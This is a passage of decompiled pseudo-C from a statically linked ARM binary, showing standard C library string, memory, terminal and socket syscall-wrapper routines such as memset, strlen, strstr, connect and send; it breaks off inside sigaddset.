      bVar18 = SCARRY4(iVar9,0x14);
      iVar10 = iVar9 + 0x14;
      bVar17 = iVar10 < 0;
      do {
        if (bVar17 == bVar18) {
          param_4 = *param_2;
          uVar13 = param_2[1];
          uVar14 = param_2[2];
          param_2 = param_2 + 3;
          *puVar3 = param_4;
          puVar3[1] = uVar13;
          puVar3[2] = uVar14;
          puVar3 = puVar3 + 3;
          bVar18 = SBORROW4(iVar10,0xc);
          iVar10 = iVar10 + -0xc;
          bVar17 = iVar10 < 0;
        }
      } while (bVar17 == bVar18);
    }
    iVar11 = iVar10 + 8;
    puVar6 = puVar3;
    if (iVar11 < 0 == SCARRY4(iVar10,8)) {
      if (iVar11 < 4) {
        param_4 = *param_2;
        param_2 = param_2 + 1;
      }
      if (iVar10 + 4 < 0 == SBORROW4(iVar11,4)) {
        uVar13 = *param_2;
        uVar14 = param_2[1];
        param_2 = param_2 + 2;
        *puVar3 = uVar13;
        puVar3[1] = uVar14;
        puVar6 = puVar3 + 2;
        iVar11 = iVar10;
      }
      else {
        puVar6 = puVar3 + 1;
        *puVar3 = param_4;
        iVar11 = iVar10 + 4;
      }
    }
    goto LAB_0002260c;
  }
  puVar7 = (uint *)((uint)param_2 & 0xfffffffc) + 1;
  uVar14 = *(uint *)((uint)param_2 & 0xfffffffc);
  if (uVar13 < 3) {
    if (uVar13 == 2) {
      puVar8 = puVar7;
      if (iVar9 < 0xc) {
LAB_00022738:
        do {
          uVar13 = uVar14 >> 0x10;
          puVar7 = puVar8 + 1;
          uVar14 = *puVar8;
          puVar6 = puVar3 + 1;
          *puVar3 = uVar13 | uVar14 << 0x10;
          iVar11 = iVar9 + -4;
          bVar17 = 3 < iVar9;
          puVar3 = puVar6;
          puVar8 = puVar7;
          iVar9 = iVar11;
        } while (bVar17);
      }
      else {
        iVar9 = iVar9 + -0xc;
        do {
          iVar10 = iVar9;
          uVar13 = uVar14 >> 0x10;
          uVar16 = *puVar7;
          uVar12 = puVar7[1];
          uVar15 = puVar7[2];
          uVar14 = puVar7[3];
          puVar7 = puVar7 + 4;
          *puVar3 = uVar13 | uVar16 << 0x10;
          puVar3[1] = uVar16 >> 0x10 | uVar12 << 0x10;
          puVar3[2] = uVar12 >> 0x10 | uVar15 << 0x10;
          puVar3[3] = uVar15 >> 0x10 | uVar14 << 0x10;
          puVar3 = puVar3 + 4;
          iVar9 = iVar10 + -0x10;
        } while (0xf < iVar10);
        iVar11 = iVar10 + -4;
        puVar6 = puVar3;
        puVar8 = puVar7;
        iVar9 = iVar11;
        if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_00022738;
      }
      param_2 = (uint *)((int)puVar7 + -2);
      goto LAB_0002260c;
    }
    puVar8 = puVar7;
    if (iVar9 < 0xc) {
LAB_000226cc:
      do {
        uVar13 = uVar14 >> 8;
        puVar7 = puVar8 + 1;
        uVar14 = *puVar8;
        puVar6 = puVar3 + 1;
        *puVar3 = uVar13 | uVar14 << 0x18;
        iVar11 = iVar9 + -4;
        bVar17 = 3 < iVar9;
        puVar3 = puVar6;
        puVar8 = puVar7;
        iVar9 = iVar11;
      } while (bVar17);
    }
    else {
      iVar9 = iVar9 + -0xc;
      do {
        iVar10 = iVar9;
        uVar13 = uVar14 >> 8;
        uVar16 = *puVar7;
        uVar12 = puVar7[1];
        uVar15 = puVar7[2];
        uVar14 = puVar7[3];
        puVar7 = puVar7 + 4;
        *puVar3 = uVar13 | uVar16 << 0x18;
        puVar3[1] = uVar16 >> 8 | uVar12 << 0x18;
        puVar3[2] = uVar12 >> 8 | uVar15 << 0x18;
        puVar3[3] = uVar15 >> 8 | uVar14 << 0x18;
        puVar3 = puVar3 + 4;
        iVar9 = iVar10 + -0x10;
      } while (0xf < iVar10);
      iVar11 = iVar10 + -4;
      puVar6 = puVar3;
      puVar8 = puVar7;
      iVar9 = iVar11;
      if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_000226cc;
    }
    param_2 = (uint *)((int)puVar7 + -3);
    goto LAB_0002260c;
  }
  puVar8 = puVar7;
  if (iVar9 < 0xc) {
LAB_000227a4:
    do {
      uVar13 = uVar14 >> 0x18;
      puVar7 = puVar8 + 1;
      uVar14 = *puVar8;
      puVar6 = puVar3 + 1;
      *puVar3 = uVar13 | uVar14 << 8;
      iVar11 = iVar9 + -4;
      bVar17 = 3 < iVar9;
      puVar3 = puVar6;
      puVar8 = puVar7;
      iVar9 = iVar11;
    } while (bVar17);
  }
  else {
    iVar9 = iVar9 + -0xc;
    do {
      iVar10 = iVar9;
      uVar13 = uVar14 >> 0x18;
      uVar16 = *puVar7;
      uVar12 = puVar7[1];
      uVar15 = puVar7[2];
      uVar14 = puVar7[3];
      puVar7 = puVar7 + 4;
      *puVar3 = uVar13 | uVar16 << 8;
      puVar3[1] = uVar16 >> 0x18 | uVar12 << 8;
      puVar3[2] = uVar12 >> 0x18 | uVar15 << 8;
      puVar3[3] = uVar15 >> 0x18 | uVar14 << 8;
      puVar3 = puVar3 + 4;
      iVar9 = iVar10 + -0x10;
    } while (0xf < iVar10);
    iVar11 = iVar10 + -4;
    puVar6 = puVar3;
    puVar8 = puVar7;
    iVar9 = iVar11;
    if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_000227a4;
  }
  param_2 = (uint *)((int)puVar7 + -1);
LAB_0002260c:
  iVar9 = iVar11 + 4;
  if (iVar11 != -4) {
    bVar17 = iVar11 + 2 < 0;
    bVar1 = (byte)*param_2;
    *(byte *)puVar6 = bVar1;
    pbVar4 = (byte *)((int)param_2 + 1);
    if (1 < iVar9) {
      pbVar4 = (byte *)((int)param_2 + 2);
      bVar1 = *(byte *)((int)param_2 + 1);
    }
    pbVar2 = (byte *)((int)puVar6 + 1);
    if (bVar17 == SBORROW4(iVar9,2)) {
      pbVar2 = (byte *)((int)puVar6 + 2);
      *(byte *)((int)puVar6 + 1) = bVar1;
    }
    pbVar5 = pbVar4;
    if (iVar9 != 2 && bVar17 == SBORROW4(iVar9,2)) {
      pbVar5 = pbVar4 + 1;
      *pbVar2 = *pbVar4;
    }
    return CONCAT44(pbVar5,param_1);
  }
  return CONCAT44(param_2,param_1);
}

// ---- memset @ 0001b170 ----

void * memset(void *__s,int __c,size_t __n)

{
  void *pvVar1;
  uint uVar2;
  size_t sVar3;
  uint *puVar4;
  uint *puVar5;
  
  sVar3 = __n;
  if (7 < (int)__n) {
    uVar2 = __c | __c << 8;
    uVar2 = uVar2 | uVar2 << 0x10;
    for (puVar4 = (uint *)__s; ((uint)puVar4 & 3) != 0; puVar4 = (uint *)((int)puVar4 + 1)) {
      *(char *)puVar4 = (char)__c;
      __n = __n - 1;
    }
    for (; sVar3 = __n, 7 < (int)__n; __n = __n - 0x20) {
      *puVar4 = uVar2;
      puVar4[1] = uVar2;
      sVar3 = __n - 8;
      if ((int)sVar3 < 8) break;
      puVar4[2] = uVar2;
      puVar4[3] = uVar2;
      sVar3 = __n - 0x10;
      if ((int)sVar3 < 8) break;
      puVar4[4] = uVar2;
      puVar4[5] = uVar2;
      puVar5 = puVar4 + 6;
      sVar3 = __n - 0x18;
      if (7 < (int)sVar3) {
        *puVar5 = uVar2;
        puVar4[7] = uVar2;
        puVar5 = puVar4 + 8;
      }
      if ((int)(__n - 0x20) < 0 != SBORROW4(sVar3,8)) break;
      puVar4 = puVar5;
    }
  }
  if (sVar3 == 0) {
    return __s;
  }
  pvVar1 = (void *)(*(code *)(&UNK_0001b1ec + (7 - sVar3) * 4))();
  return pvVar1;
}

// ---- strcmp @ 0001b210 ----

int strcmp(char *__s1,char *__s2)

{
  byte bVar1;
  uint uVar2;
  bool bVar3;
  
  do {
    uVar2 = (uint)(byte)*__s1;
    bVar1 = *__s2;
    bVar3 = uVar2 == 1;
    if (uVar2 != 0) {
      bVar3 = uVar2 == bVar1;
    }
    __s1 = (char *)((byte *)__s1 + 1);
    __s2 = (char *)((byte *)__s2 + 1);
  } while (bVar3);
  return uVar2 - bVar1;
}

// ---- strlen @ 0001b230 ----

size_t strlen(char *__s)

{
  uint uVar1;
  size_t sVar2;
  uint *puVar3;
  uint *puVar4;
  uint uVar5;
  uint uVar6;
  bool bVar7;
  bool bVar8;
  bool bVar9;
  bool bVar10;
  
  puVar3 = (uint *)((uint)__s & 0xfffffffc) + 1;
  uVar5 = *(uint *)((uint)__s & 0xfffffffc);
  uVar6 = (uint)__s & 3;
  sVar2 = -uVar6;
  if (uVar6 != 0) {
    uVar1 = uVar5 | 0xff;
    if (1 < uVar6) {
      uVar1 = uVar5 | 0xffff;
    }
    uVar5 = uVar1;
    if (1 < (int)(uVar6 - 1)) {
      uVar5 = uVar5 | 0xff0000;
    }
  }
  do {
    bVar7 = (uVar5 & 0xff) != 0;
    bVar8 = (uVar5 & 0xff00) != 0;
    bVar9 = (uVar5 & 0xff0000) != 0;
    bVar10 = (uVar5 & 0xff000000) != 0;
    puVar4 = puVar3;
    if (((bVar7 && bVar8) && bVar9) && bVar10) {
      sVar2 = sVar2 + 4;
      puVar4 = puVar3 + 1;
      uVar5 = *puVar3;
    }
    puVar3 = puVar4;
  } while (((bVar7 && bVar8) && bVar9) && bVar10);
  bVar7 = (uVar5 & 0xff) != 0;
  if (bVar7) {
    sVar2 = sVar2 + 1;
  }
  bVar8 = (uVar5 & 0xff00) != 0;
  if (bVar7 && bVar8) {
    sVar2 = sVar2 + 1;
  }
  if ((bVar7 && bVar8) && (uVar5 & 0xff0000) != 0) {
    sVar2 = sVar2 + 1;
  }
  return sVar2;
}

// ---- strchr @ 0001b290 ----

char * strchr(char *__s,int __c)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint *puVar5;
  
  uVar4 = __c & 0xff;
  for (; ((uint)__s & 3) != 0; __s = (char *)((int)__s + 1)) {
    if ((byte)*(uint *)__s == uVar4) {
      return (char *)(uint *)__s;
    }
    if ((byte)*(uint *)__s == 0) {
      return (char *)0x0;
    }
  }
  uVar2 = uVar4 | uVar4 << 8;
LAB_0001b2c8:
  do {
    puVar5 = (uint *)__s;
    uVar3 = *puVar5;
    uVar1 = uVar3 ^ (uVar2 | uVar2 << 0x10);
    __s = (char *)(puVar5 + 1);
    if (((~uVar3 ^ uVar3 + DAT_0001b378) & DAT_0001b37c) == 0) {
      if (((~uVar1 ^ uVar1 + DAT_0001b378) & DAT_0001b37c) == 0) goto LAB_0001b2c8;
    }
    if ((byte)*puVar5 == uVar4) {
      return (char *)puVar5;
    }
    if ((byte)*puVar5 == 0) {
      return (char *)0x0;
    }
    if (*(byte *)((int)puVar5 + 1) == uVar4) {
      return (char *)(byte *)((int)puVar5 + 1);
    }
    if (*(byte *)((int)puVar5 + 1) == 0) {
      return (char *)0x0;
    }
    if (*(byte *)((int)puVar5 + 2) == uVar4) {
      return (char *)(byte *)((int)puVar5 + 2);
    }
    if (*(byte *)((int)puVar5 + 2) == 0) {
      return (char *)0x0;
    }
    if (*(byte *)((int)puVar5 + 3) == uVar4) {
      return (char *)(byte *)((int)puVar5 + 3);
    }
    if (*(byte *)((int)puVar5 + 3) == 0) {
      return (char *)0x0;
    }
  } while( true );
}

// ---- strncmp @ 0001b380 ----

int strncmp(char *__s1,char *__s2,size_t __n)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  bool bVar5;
  
  if (__n < 4) {
    uVar1 = 0;
    uVar4 = uVar1;
  }
  else {
    uVar3 = __n >> 2;
    do {
      uVar1 = (uint)(byte)*__s1;
      uVar4 = (uint)(byte)*__s2;
      uVar2 = uVar1 - uVar4;
      if (uVar2 != 0) {
        uVar2 = 1;
      }
      if (uVar1 == 0) {
        uVar2 = uVar2 | 1;
      }
      if (uVar2 != 0) goto LAB_0001b484;
      uVar1 = (uint)((byte *)__s1)[1];
      uVar4 = (uint)((byte *)__s2)[1];
      uVar2 = uVar1 - uVar4;
      if (uVar2 != 0) {
        uVar2 = 1;
      }
      if (uVar1 == 0) {
        uVar2 = uVar2 | 1;
      }
      if (uVar2 != 0) goto LAB_0001b484;
      uVar4 = (uint)((byte *)__s1)[2];
      uVar1 = uVar4 - ((byte *)__s2)[2];
      if (uVar1 != 0) {
        uVar1 = 1;
      }
      if (uVar4 == 0) {
        uVar1 = uVar1 | 1;
      }
      if (uVar1 != 0) {
        return uVar4 - ((byte *)__s2)[2];
      }
      uVar1 = (uint)((byte *)__s1)[3];
      uVar4 = (uint)((byte *)__s2)[3];
      uVar2 = uVar1 - uVar4;
      if (uVar2 != 0) {
        uVar2 = 1;
      }
      if (uVar1 == 0) {
        uVar2 = uVar2 | 1;
      }
      __s1 = (char *)((byte *)__s1 + 4);
      __s2 = (char *)((byte *)__s2 + 4);
      if (uVar2 != 0) goto LAB_0001b484;
      uVar3 = uVar3 - 1;
    } while (uVar3 != 0);
    __n = __n & 3;
  }
  while (bVar5 = __n != 0, __n = __n - 1, bVar5) {
    uVar1 = (uint)(byte)*__s1;
    uVar4 = (uint)(byte)*__s2;
    uVar3 = uVar1 - uVar4;
    if (uVar3 != 0) {
      uVar3 = 1;
    }
    if (uVar1 == 0) {
      uVar3 = uVar3 | 1;
    }
    if (uVar3 != 0) break;
    __s1 = (char *)((byte *)__s1 + 1);
    __s2 = (char *)((byte *)__s2 + 1);
  }
LAB_0001b484:
  return uVar1 - uVar4;
}

// ---- strnlen @ 0001b490 ----

size_t strnlen(char *__string,size_t __maxlen)

{
  int *piVar1;
  int *piVar2;
  int *piVar3;
  size_t sVar4;
  int *piVar5;
  int *piVar6;
  
  if (__maxlen == 0) {
    sVar4 = 0;
  }
  else {
    piVar5 = (int *)(__string + __maxlen);
    piVar2 = (int *)__string;
    if (CARRY4((uint)__string,__maxlen)) {
      piVar5 = (int *)0xffffffff;
    }
    for (; piVar1 = piVar2, ((uint)piVar2 & 3) != 0; piVar2 = (int *)((int)piVar2 + 1)) {
      piVar3 = piVar2;
      if ((char)*piVar2 == '\0') goto LAB_0001b540;
    }
    while (piVar6 = piVar1, piVar3 = piVar2, piVar6 < piVar5) {
      piVar2 = piVar5;
      piVar1 = piVar6 + 1;
      if (((*piVar6 + DAT_0001b554 & DAT_0001b558) != 0) &&
         ((((piVar3 = piVar6, (char)*piVar6 == '\0' ||
            (piVar3 = (int *)((int)piVar6 + 1), *(char *)((int)piVar6 + 1) == '\0')) ||
           (piVar3 = (int *)((int)piVar6 + 2), *(char *)((int)piVar6 + 2) == '\0')) ||
          (piVar3 = (int *)((int)piVar6 + 3), *(char *)((int)piVar6 + 3) == '\0')))) break;
    }
LAB_0001b540:
    if (piVar3 < piVar5) {
      sVar4 = (int)piVar3 - (int)__string;
    }
    else {
      sVar4 = (int)piVar5 - (int)__string;
    }
  }
  return sVar4;
}

// ---- rindex @ 0001b55c ----

char * rindex(char *__s,int __c)

{
  char *pcVar1;
  char *pcVar2;
  
  if ((__c & 0xffU) == 0) {
    pcVar1 = strchr(__s,0);
  }
  else {
    pcVar1 = (char *)0x0;
    while (pcVar2 = strchr(__s,__c & 0xffU), pcVar2 != (char *)0x0) {
      __s = pcVar2 + 1;
      pcVar1 = pcVar2;
    }
  }
  return pcVar1;
}

// ---- strstr @ 0001b5ac ----

char * strstr(char *__haystack,char *__needle)

{
  char cVar1;
  char *pcVar2;
  char *pcVar3;
  char *pcVar4;
  char cVar5;
  char *pcVar6;
  bool bVar7;
  
  cVar1 = *__needle;
  if (cVar1 != '\0') {
    __haystack = __haystack + -1;
    do {
      pcVar2 = __haystack;
      __haystack = pcVar2 + 1;
      if (*__haystack == '\0') {
        return (char *)0x0;
      }
    } while (*__haystack != cVar1);
    if (__needle[1] != '\0') {
      cVar5 = pcVar2[2];
      pcVar2 = pcVar2 + 2;
      do {
        if (cVar5 == __needle[1]) {
          cVar5 = __needle[2];
          bVar7 = pcVar2[1] == cVar5;
          pcVar4 = pcVar2 + -1;
          pcVar6 = __needle + 2;
          pcVar3 = pcVar2;
          while (bVar7) {
            if (cVar5 == '\0') {
              return pcVar4;
            }
            cVar5 = pcVar6[1];
            if (pcVar3[2] != cVar5) break;
            if (cVar5 == '\0') {
              return pcVar4;
            }
            cVar5 = pcVar6[2];
            bVar7 = pcVar3[3] == cVar5;
            pcVar6 = pcVar6 + 2;
            pcVar3 = pcVar3 + 2;
          }
          if (cVar5 == '\0') {
            return pcVar4;
          }
          cVar5 = *pcVar2;
        }
        while (pcVar3 = pcVar2, cVar5 != cVar1) {
          if (cVar5 == '\0') {
            return (char *)0x0;
          }
          pcVar3 = pcVar2 + 1;
          if (*pcVar3 == cVar1) break;
          if (*pcVar3 == '\0') {
            return (char *)0x0;
          }
          pcVar2 = pcVar2 + 2;
          cVar5 = *pcVar2;
        }
        pcVar2 = pcVar3 + 1;
        cVar5 = *pcVar2;
      } while( true );
    }
  }
  return __haystack;
}

// ---- strtok_r @ 0001b6a8 ----

char * strtok_r(char *__s,char *__delim,char **__save_ptr)

{
  size_t sVar1;
  char *pcVar2;
  char *__s_00;
  
  if (__s == (char *)0x0) {
    __s = *__save_ptr;
  }
  sVar1 = strspn(__s,__delim);
  __s_00 = __s + sVar1;
  if (__s[sVar1] == '\0') {
    *__save_ptr = __s_00;
    __s_00 = (char *)0x0;
  }
  else {
    pcVar2 = strpbrk(__s_00,__delim);
    if (pcVar2 == (char *)0x0) {
      pcVar2 = (char *)rawmemchr(__s_00,0);
      *__save_ptr = pcVar2;
    }
    else {
      *pcVar2 = '\0';
      *__save_ptr = pcVar2 + 1;
    }
  }
  return __s_00;
}

// ---- __glibc_strerror_r @ 0001b720 ----

char * __glibc_strerror_r(int param_1,char *param_2,size_t param_3)

{
  strerror_r(param_1,param_2,param_3);
  return param_2;
}

// ---- strerror_r @ 0001b738 ----

char * strerror_r(int __errnum,char *__buf,size_t __buflen)

{
  int iVar1;
  size_t sVar2;
  uint uVar3;
  int extraout_r3;
  char *__s;
  int iVar4;
  char *pcVar5;
  undefined1 auStack_19 [5];
  
  iVar4 = DAT_0001b834 + 0x1b74c;
  if ((uint)__errnum < 0x7d) {
    __s = (char *)(iVar4 + DAT_0001b838);
    iVar1 = __errnum;
    while (iVar1 != 0) {
      if (*__s == '\0') {
        iVar1 = iVar1 + -1;
      }
      __s = __s + 1;
    }
    if (*__s != '\0') {
      pcVar5 = (char *)0x0;
      goto LAB_0001b7c8;
    }
  }
  iVar1 = _uintmaxtostr(auStack_19,0,__errnum,__errnum >> 0x1f,0xfffffff6,0);
  __s = (char *)(iVar1 + -0xe);
  memcpy(__s,iVar4 + DAT_0001b83c,0xe);
  pcVar5 = (char *)0x16;
LAB_0001b7c8:
  sVar2 = strlen(__s);
  if (__buf == (char *)0x0) {
    __buflen = 0;
  }
  uVar3 = sVar2 + 1;
  if (__buflen < uVar3) {
    pcVar5 = (char *)0x22;
    uVar3 = __buflen;
  }
  if (uVar3 != 0) {
    memcpy(__buf,__s,uVar3);
    __buf[uVar3 - 1] = '\0';
  }
  if (pcVar5 != (char *)0x0) {
    iVar4 = __aeabi_read_tp();
    *(char **)(iVar4 + *(int *)(extraout_r3 + 0x1b824)) = pcVar5;
  }
  return pcVar5;
}

// ---- strdup @ 0001b844 ----

char * strdup(char *__s)

{
  size_t sVar1;
  char *pcVar2;
  
  sVar1 = strlen(__s);
  pcVar2 = (char *)malloc(sVar1 + 1);
  if (pcVar2 != (char *)0x0) {
    memcpy(pcVar2,__s,sVar1 + 1);
  }
  return pcVar2;
}

// ---- strpbrk @ 0001b878 ----

char * strpbrk(char *__s,char *__accept)

{
  char cVar1;
  char *pcVar2;
  
  do {
    pcVar2 = __accept;
    if (*__s == '\0') {
      return (char *)0x0;
    }
    while( true ) {
      cVar1 = *pcVar2;
      if (cVar1 == '\0') break;
      pcVar2 = pcVar2 + 1;
      if (cVar1 == *__s) {
        return __s;
      }
    }
    __s = __s + 1;
  } while( true );
}

// ---- strtok @ 0001b8b8 ----

char * strtok(char *__s,char *__delim)

{
  char *pcVar1;
  
  pcVar1 = strtok_r(__s,__delim,(char **)(DAT_0001b8e0 + 0x1b8cc + DAT_0001b8e4));
  return pcVar1;
}

// ---- isatty @ 0001b8e8 ----

int isatty(int __fd)

{
  uint uVar1;
  int iVar2;
  termios tStack_44;
  
  uVar1 = tcgetattr(__fd,&tStack_44);
  iVar2 = 1 - uVar1;
  if (1 < uVar1) {
    iVar2 = 0;
  }
  return iVar2;
}

// ---- tcgetattr @ 0001b90c ----

int tcgetattr(int __fd,termios *__termios_p)

{
  int iVar1;
  void *__s;
  tcflag_t local_34;
  tcflag_t local_30;
  tcflag_t local_2c;
  tcflag_t local_28;
  cc_t local_24;
  undefined1 auStack_23 [19];
  
  iVar1 = ioctl(__fd,DAT_0001b984,&local_34);
  if (iVar1 == 0) {
    __termios_p->c_oflag = local_30;
    __termios_p->c_cflag = local_2c;
    __termios_p->c_lflag = local_28;
    __termios_p->c_iflag = local_34;
    __termios_p->c_line = local_24;
    __s = mempcpy(__termios_p->c_cc,auStack_23,0x13);
    memset(__s,0,0xd);
  }
  return iVar1;
}

// ---- inet_addr @ 0001b988 ----

in_addr_t inet_addr(char *__cp)

{
  int iVar1;
  in_addr local_c [2];
  
  iVar1 = inet_aton(__cp,local_c);
  if (iVar1 == 0) {
    local_c[0].s_addr = 0xffffffff;
  }
  return local_c[0].s_addr;
}

// ---- __sys_accept @ 0001b9b0 ----

uint __sys_accept(uint param_1,undefined4 param_2)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar1 = __aeabi_read_tp(param_1,param_2,param_1,DAT_0001b9f0);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1b9dc)) = -extraout_r2;
    param_1 = 0xffffffff;
  }
  return param_1;
}

// ---- accept @ 0001b9f4 ----

int accept(int __fd,sockaddr *__addr,socklen_t *__addr_len)

{
  int iVar1;
  undefined4 uVar2;
  
  if (*(int *)(DAT_0001ba60 + 0x1ba08 + DAT_0001ba64) == 0) {
    iVar1 = __sys_accept();
    return iVar1;
  }
  uVar2 = __libc_enable_asynccancel();
  iVar1 = __sys_accept(__fd,__addr,__addr_len);
  __libc_disable_asynccancel(uVar2);
  return iVar1;
}

// ---- bind @ 0001ba68 ----

int bind(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < (uint)__fd) {
    iVar1 = __aeabi_read_tp(__fd,__addr,__fd,DAT_0001baa8);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1ba94)) = -extraout_r2;
    __fd = -1;
  }
  return __fd;
}

// ---- __sys_connect @ 0001baac ----

uint __sys_connect(uint param_1,undefined4 param_2)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar1 = __aeabi_read_tp(param_1,param_2,param_1,DAT_0001baec);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1bad8)) = -extraout_r2;
    param_1 = 0xffffffff;
  }
  return param_1;
}

// ---- connect @ 0001baf0 ----

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  undefined4 uVar2;
  
  if (*(int *)(DAT_0001bb5c + 0x1bb04 + DAT_0001bb60) == 0) {
    iVar1 = __sys_connect();
    return iVar1;
  }
  uVar2 = __libc_enable_asynccancel();
  iVar1 = __sys_connect(__fd,__addr,__len);
  __libc_disable_asynccancel(uVar2);
  return iVar1;
}

// ---- getsockname @ 0001bb64 ----

int getsockname(int __fd,sockaddr *__addr,socklen_t *__len)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < (uint)__fd) {
    iVar1 = __aeabi_read_tp(__fd,__addr,__fd,DAT_0001bba4);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1bb90)) = -extraout_r2;
    __fd = -1;
  }
  return __fd;
}

// ---- getsockopt @ 0001bba8 ----

int getsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t *__optlen)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < (uint)__fd) {
    iVar1 = __aeabi_read_tp(__fd,__level,__fd,DAT_0001bbec);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1bbd8)) = -extraout_r2;
    __fd = -1;
  }
  return __fd;
}

// ---- listen @ 0001bbf0 ----

int listen(int __fd,int __n)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < (uint)__fd) {
    iVar1 = __aeabi_read_tp(__fd,__n,__fd,DAT_0001bc2c);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1bc1c)) = -extraout_r2;
    __fd = -1;
  }
  return __fd;
}

// ---- __sys_recv @ 0001bc30 ----

uint __sys_recv(uint param_1,undefined4 param_2)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar1 = __aeabi_read_tp(param_1,param_2,param_1,DAT_0001bc70);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1bc5c)) = -extraout_r2;
    param_1 = 0xffffffff;
  }
  return param_1;
}

// ---- recv @ 0001bc74 ----

ssize_t recv(int __fd,void *__buf,size_t __n,int __flags)

{
  ssize_t sVar1;
  undefined4 uVar2;
  
  if (*(int *)(DAT_0001bcdc + 0x1bc88 + DAT_0001bce0) == 0) {
    sVar1 = __sys_recv();
    return sVar1;
  }
  uVar2 = __libc_enable_asynccancel();
  sVar1 = __sys_recv(__fd,__buf,__n,__flags);
  __libc_disable_asynccancel(uVar2);
  return sVar1;
}

// ---- __sys_recvfrom @ 0001bce4 ----

uint __sys_recvfrom(uint param_1,undefined4 param_2)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar1 = __aeabi_read_tp(param_1,param_2,param_1,DAT_0001bd28);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1bd18)) = -extraout_r2;
    param_1 = 0xffffffff;
  }
  return param_1;
}

// ---- recvfrom @ 0001bd2c ----

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  ssize_t sVar1;
  undefined4 uVar2;
  
  if (*(int *)(DAT_0001bdac + 0x1bd40 + DAT_0001bdb0) == 0) {
    sVar1 = __sys_recvfrom();
    return sVar1;
  }
  uVar2 = __libc_enable_asynccancel();
  sVar1 = __sys_recvfrom(__fd,__buf,__n,__flags,__addr,__addr_len);
  __libc_disable_asynccancel(uVar2);
  return sVar1;
}

// ---- __sys_send @ 0001bdb4 ----

uint __sys_send(uint param_1,undefined4 param_2)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar1 = __aeabi_read_tp(param_1,param_2,param_1,DAT_0001bdf4);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1bde0)) = -extraout_r2;
    param_1 = 0xffffffff;
  }
  return param_1;
}

// ---- send @ 0001bdf8 ----

ssize_t send(int __fd,void *__buf,size_t __n,int __flags)

{
  ssize_t sVar1;
  undefined4 uVar2;
  
  if (*(int *)(DAT_0001be60 + 0x1be0c + DAT_0001be64) == 0) {
    sVar1 = __sys_send();
    return sVar1;
  }
  uVar2 = __libc_enable_asynccancel();
  sVar1 = __sys_send(__fd,__buf,__n,__flags);
  __libc_disable_asynccancel(uVar2);
  return sVar1;
}

// ---- __sys_sendto @ 0001be68 ----

uint __sys_sendto(uint param_1,undefined4 param_2)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar1 = __aeabi_read_tp(param_1,param_2,param_1,DAT_0001beb0);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1be9c)) = -extraout_r2;
    param_1 = 0xffffffff;
  }
  return param_1;
}

// ---- sendto @ 0001beb4 ----

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  ssize_t sVar1;
  undefined4 uVar2;
  
  if (*(int *)(DAT_0001bf34 + 0x1bec8 + DAT_0001bf38) == 0) {
    sVar1 = __sys_sendto();
    return sVar1;
  }
  uVar2 = __libc_enable_asynccancel();
  sVar1 = __sys_sendto(__fd,__buf,__n,__flags,__addr,__addr_len);
  __libc_disable_asynccancel(uVar2);
  return sVar1;
}

// ---- setsockopt @ 0001bf3c ----

int setsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t __optlen)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < (uint)__fd) {
    iVar1 = __aeabi_read_tp(__fd,__level,__fd,DAT_0001bf80);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1bf6c)) = -extraout_r2;
    __fd = -1;
  }
  return __fd;
}

// ---- socket @ 0001bf84 ----

int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < (uint)__domain) {
    iVar1 = __aeabi_read_tp(__domain,__type,__domain,DAT_0001bfc4);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1bfb0)) = -extraout_r2;
    __domain = -1;
  }
  return __domain;
}

// ---- sigaddset @ 0001bfc8 ----

int sigaddset(sigset_t *__set,int __signo)

{
  int iVar1;
  int iVar2;
  int extraout_r2;
  
  if ((__signo < 1) || (0x40 < __signo)) {
    iVar1 = __aeabi_read_tp(__set,__signo,DAT_0001c014);
    iVar2 = -1;
